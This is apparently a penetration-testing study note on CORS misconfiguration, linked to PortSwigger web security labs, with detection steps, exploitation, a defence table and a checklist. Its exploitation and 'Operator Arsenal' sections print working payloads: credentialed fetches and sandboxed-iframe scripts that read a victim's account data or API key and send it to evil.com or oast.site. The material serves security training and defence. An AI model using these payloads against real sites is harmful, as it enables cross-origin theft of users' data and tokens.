# 🌐 CORS Misconfiguration
> 🏛️ [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]

> [!TLDR]
> **WHEN:** The app sets `Access-Control-Allow-Origin` loosely (reflects `Origin`, allows `null`, or trusts weak patterns) together with `Allow-Credentials: true`.
>
> **FLOW:** TEST `Origin` REFLECTION → + CREDENTIALS? → HOST MALICIOUS JS → READ VICTIM'S CROSS-ORIGIN DATA
>
> **PRIMARY CHECKS:** reflected `Origin` · `null` origin · `ACAC: true` · subdomain/regex trust
>
> **GOAL:** Read authenticated responses (API data, tokens) from the victim's session cross-origin.

---

## 🎯 OBJECTIVE

CORS relaxes the same-origin policy. Misconfigured, it lets an attacker's site read responses from the target using the **victim's cookies**. The dangerous combo is an `Access-Control-Allow-Origin` that reflects arbitrary origins **plus** `Access-Control-Allow-Credentials: true`.

---

# 🔎 01 — DETECTION

> [!CHECK]
> Add an `Origin` header and inspect the response's ACA* headers.
```http
GET /api/account HTTP/1.1
Origin: https://evil.com
```
Flag if the response contains:
```http
Access-Control-Allow-Origin: https://evil.com     ← reflects your origin
Access-Control-Allow-Credentials: true             ← + credentials = exploitable
```

---

# 💥 02 — EXPLOITATION

## Reflected origin + credentials
```html
<script>
fetch('https://target/api/account',{credentials:'include'})
 .then(r=>r.text()).then(d=>fetch('https://evil.com/?'+encodeURIComponent(d)));
</script>
```
Victim visits your page → their browser sends cookies → you read & exfiltrate their data.

## `null` origin trust
> [!WHEN]
> Server allows `Origin: null`. Sandboxed iframes and some redirects produce a `null` origin.
```html
<iframe sandbox="allow-scripts allow-top-navigation allow-forms"
 srcdoc="<script>fetch('https://target/api/account',{credentials:'include'}).then(r=>r.text()).then(d=>location='https://evil.com/?'+d)</script>"></iframe>
```

## Weak allowlist patterns
```text
- Trusts any subdomain → find/host on a vulnerable/takeover-able subdomain
- Naive regex: target.com matched anywhere → eviltarget.com, target.com.evil.com
- Prefix/suffix match → target.com.evil.com or evil-target.com
```

> [!WARNING]
> `Access-Control-Allow-Origin: *` is **not** exploitable for credentialed reads — browsers forbid `*` with credentials. You need a *reflected specific origin* + `ACAC: true` (or a trusted origin you control via XSS/takeover).

---

# 🧪 03 — VERIFICATION

> [!SUCCESS]
> Your attacker-origin page reads the target's authenticated response (account data, API key, CSRF token) and exfiltrates it. Confirm it works in a victim session, not just same-origin.

---

# 🛡️ 04 — DEFENSE

| Control | Why |
|---|---|
| Strict origin allowlist | Exact-match known origins; no reflection |
| Never reflect arbitrary `Origin` | Especially not with credentials |
| Don't allow `null` | Remove it from trusted origins |
| Avoid credentials cross-origin | If data isn't sensitive, drop `ACAC: true` |

---

# ⚡ 05 — QUICK REFERENCE

| Test | Signal |
|---|---|
| `Origin: evil.com` | reflected in `ACAO`? |
| `+ ACAC: true` | credentialed read possible |
| `Origin: null` | allowed? → sandboxed iframe |
| subdomain/regex | weak matching → controllable origin |

---

# 🧠 06 — MUST REMEMBER

> [!ABSTRACT]
> **Reflected `Origin` + `Allow-Credentials: true` = read the victim's authenticated data.** `*` alone is harmless for credentialed requests — the exploit needs a *specific* attacker-controlled origin to be trusted. Also test `null` and sloppy subdomain/regex matching. The payoff is cross-origin theft of API data, tokens, or CSRF secrets.

---

# 🧰 OPERATOR ARSENAL

### Detect
```bash
curl -s https://target/api/account -H 'Origin: https://evil.com' -I | grep -i access-control
# look for: Access-Control-Allow-Origin: https://evil.com  +  Allow-Credentials: true
```
### Exfil PoC (reflected origin + credentials)
```html
<script>
fetch('https://target/api/account',{credentials:'include'})
 .then(r=>r.text()).then(d=>new Image().src='https://oast.site/?'+btoa(d));
</script>
```
### null-origin PoC
```html
<iframe sandbox="allow-scripts allow-top-navigation allow-forms" srcdoc="
<script>fetch('https://target/api/key',{credentials:'include'}).then(r=>r.text()).then(d=>location='https://oast.site/?'+d)</scr'+'ipt>"></iframe>
```

# ✅ ENGAGEMENT CHECKLIST
> [!CHECK]
> - [ ] `Origin` reflected into `ACAO`?
> - [ ] `Allow-Credentials: true` alongside? (the exploitable combo)
> - [ ] `null` origin trusted? → sandboxed iframe
> - [ ] Weak subdomain/regex matching? (controllable origin)
> - [ ] Exfiltrated real authenticated data cross-origin

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]
